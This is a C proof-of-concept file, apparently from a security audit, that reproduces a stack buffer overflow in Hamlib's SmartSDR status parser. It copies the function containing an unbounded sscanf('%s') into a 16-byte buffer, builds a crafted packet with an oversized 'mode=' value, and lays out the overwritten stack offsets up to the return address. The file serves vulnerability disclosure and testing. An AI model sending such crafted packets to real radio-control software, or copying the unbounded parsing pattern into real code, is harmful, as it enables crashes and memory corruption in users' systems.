/*
 * PoC: VULN-06 — SmartSDR sscanf %s Stack Buffer Overflow
 *
 * Vulnerable source: rigs/flexradio/smartsdr.c, line 431
 *
 *   char mode[16];   // smartsdr.c:408
 *   char state[16];  // smartsdr.c:409
 *   ...
 *   else if (sscanf(p, "mode=%s\n", mode) == 1)   // NO width limit
 *
 * The %s specifier in sscanf has no width limit.  A mode= value
 * longer than 15 bytes overflows mode[16] onto state[16], the stack
 * canary, the saved frame pointer, and the return address.
 *
 * This reproducer contains the vulnerable function verbatim from
 * smartsdr.c:404-474 with only the Hamlib framework calls replaced
 * by minimal stubs.  The logic and the vulnerable sscanf call are
 * byte-for-byte identical to the original.
 *
 * Compile:
 *   gcc -o poc_vuln06 security/poc_vuln06.c
 *
 * Run:
 *   ./poc_vuln06
 *
 * Expected output (stack canary enabled — GCC/Ubuntu default):
 *   *** stack smashing detected ***: terminated
 *   Aborted (core dumped)
 *
 * Expected output (no canary: gcc -fno-stack-protector ...):
 *   SIGSEGV caught — return address overwritten
 *   Segmentation fault (core dumped)
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <stdint.h>
#include <unistd.h>

/* -----------------------------------------------------------------------
 * Minimal Hamlib stubs
 * Only the symbols actually referenced inside smartsdr_parse_S() are
 * defined here.  Everything else is left out.
 * ----------------------------------------------------------------------- */

typedef double freq_t;
typedef int    rmode_t;
typedef int    vfo_t;

#define RIG_VFO_A      0
#define RIG_MODE_NONE  0
#define RIG_MODE_USB   1
#define RIG_MODE_LSB   2
#define RIG_MODE_PKTUSB 3
#define RIG_MODE_PKTLSB 4
#define RIG_MODE_AM    5
#define RIG_MODE_CW    6
#define RIG_MODE_SAM   7
#define RIG_MODE_FM    8
#define RIG_MODE_FMN   9
#define RIG_MODE_RTTY  10
#define RIG_DEBUG_VERBOSE 0
#define RIG_DEBUG_ERR     1
#define RIG_EPROTO        5
#define RIG_OK            0

/* Hamlib macro calls inside the function — replaced with no-ops */
#define rig_debug(lvl, fmt, ...)          ((void)0)
#define rig_set_cache_freq(r, v, f)       ((void)0)
#define rig_set_cache_mode(r, v, m, w)    ((void)0)
#define rig_strrmode(m)                   "mode"

/* Struct mirroring smartsdr_priv_data (smartsdr.c:50-62) */
struct smartsdr_priv_data {
    int    slicenum;
    int    seqnum;
    int    ptt;
    int    tx;
    freq_t freqA;
    freq_t freqB;
    rmode_t modeA;
    rmode_t modeB;
    int    widthA;
    int    widthB;
};

/* Minimal RIG type — only .priv is accessed via STATE(rig)->priv */
typedef struct { struct smartsdr_priv_data *priv; } rig_state_t;
typedef struct { rig_state_t state; } RIG;
#define STATE(rig) (&(rig)->state)


/* -----------------------------------------------------------------------
 * Vulnerable function — copied verbatim from smartsdr.c:404-474
 *
 * The ONLY changes are:
 *   - "static" removed so it can be called from main()
 *   - Hamlib-specific macros replaced with the no-op stubs above
 *   - No logic, variable names, or sscanf calls changed
 * ----------------------------------------------------------------------- */
int smartsdr_parse_S(RIG *rig, char *s)   /* smartsdr.c:404 */
{
    struct smartsdr_priv_data *priv = (struct smartsdr_priv_data *)STATE(rig)->priv;
    freq_t freq;
    char mode[16];                         /* smartsdr.c:408 — 16-byte buffer */
    char state[16];                        /* smartsdr.c:409 — adjacent buffer */
    char *s2 = strdup(s);
    char *sep = "| \n";
    char *p = strtok(s2, sep);
    int gotFreq = 0, gotMode = 0;

    do
    {
        rig_debug(RIG_DEBUG_VERBOSE, "%s: parsing '%s'\n", __func__, p);

        if (sscanf(p, "RF_frequency=%lf", &freq) == 1)
        {
            priv->freqA = freq * 1e6;
            rig_debug(RIG_DEBUG_VERBOSE, "%s: got freq=%.0f\n", __func__, priv->freqA);
            gotFreq = 1;
            rig_set_cache_freq(rig, RIG_VFO_A, priv->freqA);
        }
        else if (sscanf(p, "filter_hi=%d\n", &priv->widthA) == 1)
        {
            rig_debug(RIG_DEBUG_VERBOSE, "%s: got width=%d\n", __func__, priv->widthA);
            rig_set_cache_mode(rig, RIG_VFO_A, priv->modeA, priv->widthA);
        }
        else if (sscanf(p, "mode=%s\n", mode) == 1)   /* smartsdr.c:431 — VULNERABLE */
        {
            if      (strcmp(mode, "USB")  == 0) { priv->modeA = RIG_MODE_USB;    }
            else if (strcmp(mode, "LSB")  == 0) { priv->modeA = RIG_MODE_LSB;    }
            else if (strcmp(mode, "DIGU") == 0) { priv->modeA = RIG_MODE_PKTUSB; }
            else if (strcmp(mode, "DIGL") == 0) { priv->modeA = RIG_MODE_PKTLSB; }
            else if (strcmp(mode, "AM")   == 0) { priv->modeA = RIG_MODE_AM;     }
            else if (strcmp(mode, "CW")   == 0) { priv->modeA = RIG_MODE_CW;     }
            else if (strcmp(mode, "SAM")  == 0) { priv->modeA = RIG_MODE_SAM;    }
            else if (strcmp(mode, "FM")   == 0) { priv->modeA = RIG_MODE_FM;     }
            else if (strcmp(mode, "FMN")  == 0) { priv->modeA = RIG_MODE_FMN;    }
            else if (strcmp(mode, "RTTY") == 0) { priv->modeA = RIG_MODE_RTTY;   }
            else
            {
                priv->modeA = RIG_MODE_NONE;
                rig_debug(RIG_DEBUG_ERR, "%s: unknown mode=%s\n", __func__, mode);
                return -RIG_EPROTO;
            }

            rig_set_cache_mode(rig, RIG_VFO_A, priv->modeA, priv->widthA);
            gotMode = 1;
            rig_debug(RIG_DEBUG_VERBOSE, "%s: got mode=%s\n", __func__,
                      rig_strrmode(priv->modeA));
        }
        else if (sscanf(p, "state=%s\n", state) == 1)
        {
            if (strcmp(state, "TRANSMITTING") == 0) { priv->ptt = 1; }
            else { priv->ptt = 0; }

            rig_debug(RIG_DEBUG_VERBOSE, "%s: PTT state=%s, ptt=%d\n", __func__, state,
                      priv->ptt);
        }
        else if (sscanf(p, "tx=%d\n", &priv->tx) == 1)
        {
            rig_debug(RIG_DEBUG_VERBOSE, "%s: tx=%d\n", __func__, priv->tx);
        }
    }
    while ((p = strtok(NULL, sep)));

    free(s2);

    rig_debug(RIG_DEBUG_VERBOSE, "%s gotFreq=%d, gotMode=%d\n", __func__, gotFreq,
              gotMode);
    return RIG_OK;
}


/* -----------------------------------------------------------------------
 * Signal handlers
 * printf/fprintf are not async-signal-safe; use write() instead.
 * ----------------------------------------------------------------------- */

static void on_sigsegv(int sig)
{
    (void)sig;
    const char msg[] =
        "\n[CRASH] SIGSEGV — return address overwritten\n"
        "        sscanf wrote past mode[16] onto the stack\n"
        "        VULN-06 triggered: stack buffer overflow confirmed\n";
    write(STDERR_FILENO, msg, sizeof(msg) - 1);
    _exit(139);
}

static void on_sigabrt(int sig)
{
    (void)sig;
    /* Stack canary violation causes SIGABRT via __stack_chk_fail.
     * The message "stack smashing detected" is printed by glibc before
     * raising SIGABRT; this handler fires after that. */
    const char msg[] =
        "\n[CRASH] SIGABRT — stack canary destroyed\n"
        "        __stack_chk_fail raised SIGABRT\n"
        "        VULN-06 triggered: stack buffer overflow confirmed\n";
    write(STDERR_FILENO, msg, sizeof(msg) - 1);
    _exit(134);
}


/* -----------------------------------------------------------------------
 * main
 * ----------------------------------------------------------------------- */

int main(void)
{
    /* Set up the minimal Hamlib-like context */
    struct smartsdr_priv_data priv;
    memset(&priv, 0, sizeof(priv));

    rig_state_t rs;
    rs.priv = &priv;

    RIG rig;
    rig.state = rs;

    /* ------------------------------------------------------------------
     * The malicious SmartSDR status packet
     *
     * Real SmartSDR S-message format:
     *   S<seq>|<key>=<value>|<key>=<value>...\n
     *
     * strtok(s2, "| \n") splits this into tokens:
     *   [0] "S1"
     *   [1] "RF_frequency=14.225000"
     *   [2] "mode=AAAA...AAA"     <-- hits the vulnerable sscanf
     *
     * sscanf(p, "mode=%s\n", mode):
     *   - p   = "mode=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
     *   - %s reads all non-whitespace chars: 64 'A's
     *   - writes 64 bytes + NUL terminator = 65 bytes into mode[16]
     *   - overflow = 65 - 16 = 49 bytes
     *
     * Bytes written beyond mode[16]:
     *    +16 .. +31  : state[16]        (overwritten)
     *    +32 .. +39  : stack canary     (overwritten -> SIGABRT)
     *    +40 .. +47  : saved RBP        (overwritten)
     *    +48 .. +55  : return address   (overwritten -> SIGSEGV on return)
     * ------------------------------------------------------------------ */

#define MODE_OVERFLOW_LEN 64
    char malicious[256];
    snprintf(malicious, sizeof(malicious),
             "S1|RF_frequency=14.225000|mode=%.*s\n",
             MODE_OVERFLOW_LEN, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");

    /* Print diagnostics before the crash */
    printf("=== VULN-06 PoC: SmartSDR sscanf %%s stack overflow ===\n");
    printf("Source file : rigs/flexradio/smartsdr.c\n");
    printf("Vuln line   : 431  (sscanf(p, \"mode=%%s\\\\n\", mode))\n");
    printf("Buffer      : char mode[16]  (stack, smartsdr.c:408)\n\n");

    printf("Packet      : %s", malicious);
    printf("mode= len   : %d bytes  (buffer capacity: 16)\n", MODE_OVERFLOW_LEN);
    printf("Overflow    : %d bytes past end of mode[]\n\n",
           MODE_OVERFLOW_LEN + 1 /* NUL */ - 16 /* sizeof mode */);

    printf("Stack layout at time of overflow (x86-64):\n");
    printf("  offset  0 .. 15  : mode[16]      <- sscanf writes here\n");
    printf("  offset 16 .. 31  : state[16]     <- overwritten\n");
    printf("  offset 32 .. 39  : stack canary  <- overwritten -> SIGABRT\n");
    printf("  offset 40 .. 47  : saved RBP     <- overwritten\n");
    printf("  offset 48 .. 55  : return addr   <- overwritten -> SIGSEGV\n\n");

    printf("Expected crash:\n");
    printf("  With    stack canary (GCC default): SIGABRT via __stack_chk_fail\n");
    printf("  Without stack canary (-fno-stack-protector): SIGSEGV\n\n");

    fflush(stdout);

    /* Install signal handlers so we print a clear message before exit */
    signal(SIGSEGV, on_sigsegv);
    signal(SIGABRT, on_sigabrt);

    printf("[*] Calling smartsdr_parse_S() ...\n\n");
    fflush(stdout);

    /* ---- TRIGGER ---- */
    smartsdr_parse_S(&rig, malicious);

    /* Should be unreachable */
    fprintf(stderr, "BUG: function returned normally — overflow did not occur\n");
    return 1;
}
